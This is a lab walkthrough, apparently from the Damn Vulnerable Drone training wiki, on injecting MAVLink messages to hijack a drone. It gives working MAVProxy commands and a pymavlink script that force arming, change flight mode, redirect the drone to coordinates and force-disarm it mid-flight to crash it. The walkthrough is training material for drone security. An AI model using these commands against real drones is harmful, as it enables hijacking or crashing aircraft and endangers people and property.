# MAVLink Injection Attack

**Category:** Injection

**Tagline:** *Manipulating MAVLink messages to alter the behavior of a drone.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/MAVLink-Injection-Attack)

---

## Description

A MAVLink injection attack involves intercepting and injecting malicious MAVLink messages into the communication between a drone and its ground control station. This can be used to alter the behavior of the drone — including changing flight modes, issuing command overrides, injecting telemetry, or redirecting navigation.

MAVLink is a lightweight message protocol used by most modern drones, and in many systems it lacks authentication or message signing, making it susceptible to injection.

---

## Resources

- [MAVLink](https://mavlink.io/en/)
- [MAVProxy](https://github.com/ArduPilot/MAVProxy)

---

## Solution Guide

### Step 1. Install MAVProxy

```bash
sudo apt-get install python3-dev python3-opencv python3-wxgtk4.0 \
python3-pip python3-matplotlib python3-lxml python3-pygame

pip3 install PyYAML mavproxy --user
echo 'export PATH="$PATH:$HOME/.local/bin"' >> ~/.bashrc
```

### Step 2. Connect to the Drone

Use one of the following methods depending on your setup:

**Serial:**
```bash
mavproxy.py --master=/dev/ttyUSB0 --baudrate=57600
```

**UDP (Non-WiFi / Docker mode):**
```bash
mavproxy.py --master=udp:10.13.0.3:14550
```

**TCP:**
```bash
mavproxy.py --master=tcp:10.13.0.3:5760
```

### Step 3. Inject Commands

Once connected via MAVProxy, you can inject various commands:

```bash
# Force ARM
arm throttle

# Change flight mode
mode GUIDED

# Force landing
land

# Send to specific location (lat lon alt)
guided 37.7749 -122.4194 50

# Emergency disarm (crash the drone)
disarm force
```

### Step 4. Python-Based Injection

For automated injection using pymavlink:

```python
from pymavlink import mavutil

mav = mavutil.mavlink_connection('udp:10.13.0.3:14550')
mav.wait_heartbeat()

# Inject a mode change to GUIDED
mav.set_mode_apm('GUIDED')

# Inject a goto command
mav.mav.mission_item_send(
    mav.target_system,
    mav.target_component,
    0,
    mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT,
    mavutil.mavlink.MAV_CMD_NAV_WAYPOINT,
    2, 1, 0, 0, 0, 0,
    37.7749, -122.4194, 50
)
```
